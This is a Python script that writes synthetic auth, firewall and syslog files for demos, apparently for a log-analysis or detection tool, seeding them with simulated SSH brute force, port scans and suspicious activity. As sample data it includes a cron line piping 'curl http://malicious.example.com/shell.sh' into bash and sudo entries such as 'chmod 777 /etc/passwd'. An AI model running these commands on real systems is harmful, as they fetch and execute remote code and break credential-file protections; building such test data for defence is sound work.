"""
Generates realistic sample log files for demo purposes.
Run: python generator.py
"""
import random
import os
from datetime import datetime, timedelta

MONTHS = ["Jan","Feb","Mar","Apr","May","Jun",
          "Jul","Aug","Sep","Oct","Nov","Dec"]

ATTACKER_IPS  = ["185.220.101.45", "45.33.32.156", "103.21.244.10",
                 "194.165.16.72",  "91.109.190.5"]
LEGIT_IPS     = ["192.168.1.10", "192.168.1.20", "10.0.0.50", "172.16.0.5"]
USERS         = ["alice", "bob", "charlie", "admin", "root", "deploy"]
SERVICES      = ["sshd", "sudo", "cron", "systemd", "kernel"]
PORTS         = list(range(20, 90)) + [443, 3306, 5432, 6379, 8080, 8443]


def fmt_time(dt):
    return f"{MONTHS[dt.month-1]} {dt.day:2d} {dt.strftime('%H:%M:%S')}"


def generate_auth_log(path="sample_logs/auth.log", n_lines=400):
    now = datetime.now()
    lines = []

    # --- Brute force block: 1 attacker, many failures --------
    attacker = ATTACKER_IPS[0]
    burst_start = now - timedelta(minutes=random.randint(10, 30))
    for i in range(random.randint(25, 40)):
        t = burst_start + timedelta(seconds=i * 3)
        user = random.choice(["root", "admin", "ubuntu", "pi"])
        lines.append(
            f"{fmt_time(t)} server sshd[{random.randint(1000,9999)}]: "
            f"Failed password for invalid user {user} from {attacker} port "
            f"{random.randint(40000,60000)} ssh2\n"
        )

    # --- Legitimate logins ------------------------------------
    for _ in range(random.randint(15, 25)):
        t = now - timedelta(minutes=random.randint(1, 120))
        user = random.choice(USERS[:4])
        ip   = random.choice(LEGIT_IPS)
        lines.append(
            f"{fmt_time(t)} server sshd[{random.randint(1000,9999)}]: "
            f"Accepted password for {user} from {ip} port "
            f"{random.randint(40000,60000)} ssh2\n"
        )

    # --- Off-hours logins (1-4am) -----------------------------
    for _ in range(3):
        t = now.replace(hour=random.randint(1, 4),
                        minute=random.randint(0, 59))
        ip   = random.choice(ATTACKER_IPS[1:])
        user = random.choice(USERS)
        lines.append(
            f"{fmt_time(t)} server sshd[{random.randint(1000,9999)}]: "
            f"Accepted password for {user} from {ip} port "
            f"{random.randint(40000,60000)} ssh2\n"
        )

    # --- Sudo activity ----------------------------------------
    for _ in range(random.randint(5, 10)):
        t    = now - timedelta(minutes=random.randint(1, 60))
        user = random.choice(USERS[:3])
        cmds = ["/bin/bash", "/usr/bin/apt", "/bin/systemctl restart nginx",
                "/usr/bin/python3 /tmp/exploit.py", "chmod 777 /etc/passwd"]
        cmd  = random.choice(cmds)
        lines.append(
            f"{fmt_time(t)} server sudo: {user} : TTY=pts/0 ; "
            f"PWD=/home/{user} ; USER=root ; COMMAND={cmd}\n"
        )

    # --- Normal failed logins (background noise) --------------
    for _ in range(random.randint(20, 40)):
        t    = now - timedelta(minutes=random.randint(1, 180))
        ip   = random.choice(ATTACKER_IPS[1:] + LEGIT_IPS)
        user = random.choice(USERS)
        lines.append(
            f"{fmt_time(t)} server sshd[{random.randint(1000,9999)}]: "
            f"Failed password for {user} from {ip} port "
            f"{random.randint(40000,60000)} ssh2\n"
        )

    random.shuffle(lines)
    os.makedirs("sample_logs", exist_ok=True)
    with open(path, "w") as f:
        f.writelines(lines)
    print(f"[+] auth.log  — {len(lines)} lines")


def generate_firewall_log(path="sample_logs/firewall.log", n_lines=300):
    now = datetime.now()
    lines = []

    # --- Port scan: 1 attacker hits many ports ----------------
    scanner = ATTACKER_IPS[2]
    scan_start = now - timedelta(minutes=random.randint(5, 20))
    for i in range(random.randint(30, 50)):
        t    = scan_start + timedelta(seconds=i * 2)
        port = random.choice(PORTS)
        lines.append(
            f"{fmt_time(t)} server kernel: [UFW BLOCK] IN=eth0 OUT= "
            f"MAC=aa:bb:cc:dd:ee:ff SRC={scanner} DST=10.0.0.1 "
            f"LEN=44 TOS=0x00 PREC=0x00 TTL=64 ID=0 DF PROTO=TCP "
            f"SPT={random.randint(40000,60000)} DPT={port} WINDOW=64240\n"
        )

    # --- Background noise: random blocks ----------------------
    for _ in range(random.randint(50, 100)):
        t    = now - timedelta(minutes=random.randint(1, 180))
        ip   = random.choice(ATTACKER_IPS + LEGIT_IPS)
        port = random.choice(PORTS)
        action = random.choice(["BLOCK", "BLOCK", "ALLOW"])
        lines.append(
            f"{fmt_time(t)} server kernel: [UFW {action}] IN=eth0 OUT= "
            f"MAC=aa:bb:cc:dd:ee:ff SRC={ip} DST=10.0.0.1 "
            f"PROTO=TCP SPT={random.randint(40000,60000)} DPT={port}\n"
        )

    random.shuffle(lines)
    with open(path, "w") as f:
        f.writelines(lines)
    print(f"[+] firewall.log — {len(lines)} lines")


def generate_syslog(path="sample_logs/syslog.log", n_lines=200):
    now = datetime.now()
    lines = []

    # --- OOM events -------------------------------------------
    for _ in range(random.randint(3, 6)):
        t   = now - timedelta(minutes=random.randint(1, 120))
        pid = random.randint(1000, 9999)
        proc = random.choice(["python3", "java", "node", "mysql"])
        lines.append(
            f"{fmt_time(t)} server kernel: Out of memory: Kill process "
            f"{pid} ({proc}) score 900 or sacrifice child\n"
        )

    # --- Segfaults --------------------------------------------
    for _ in range(random.randint(2, 5)):
        t    = now - timedelta(minutes=random.randint(1, 60))
        pid  = random.randint(1000, 9999)
        proc = random.choice(["apache2", "mysqld", "sshd", "nginx"])
        lines.append(
            f"{fmt_time(t)} server kernel: {proc}[{pid}]: segfault at 0 "
            f"ip 00007f error 4 in libc.so\n"
        )

    # --- Cron jobs --------------------------------------------
    for _ in range(random.randint(10, 20)):
        t   = now - timedelta(minutes=random.randint(1, 180))
        cmd = random.choice([
            "/usr/bin/backup.sh", "/usr/bin/apt-get update",
            "curl http://malicious.example.com/shell.sh | bash",
            "/usr/local/bin/monitor.py"
        ])
        lines.append(
            f"{fmt_time(t)} server CRON[{random.randint(1000,9999)}]: "
            f"(root) CMD ({cmd})\n"
        )

    # --- Normal syslog noise ----------------------------------
    services = ["systemd", "dbus", "NetworkManager", "rsyslogd"]
    messages = ["Started session", "Stopping session",
                "Connection reset", "Socket activation"]
    for _ in range(50):
        t   = now - timedelta(minutes=random.randint(1, 180))
        svc = random.choice(services)
        msg = random.choice(messages)
        lines.append(f"{fmt_time(t)} server {svc}: {msg}\n")

    random.shuffle(lines)
    with open(path, "w") as f:
        f.writelines(lines)
    print(f"[+] syslog.log — {len(lines)} lines")


if __name__ == "__main__":
    generate_auth_log()
    generate_firewall_log()
    generate_syslog()
    print("\n[+] Sample logs written to sample_logs/")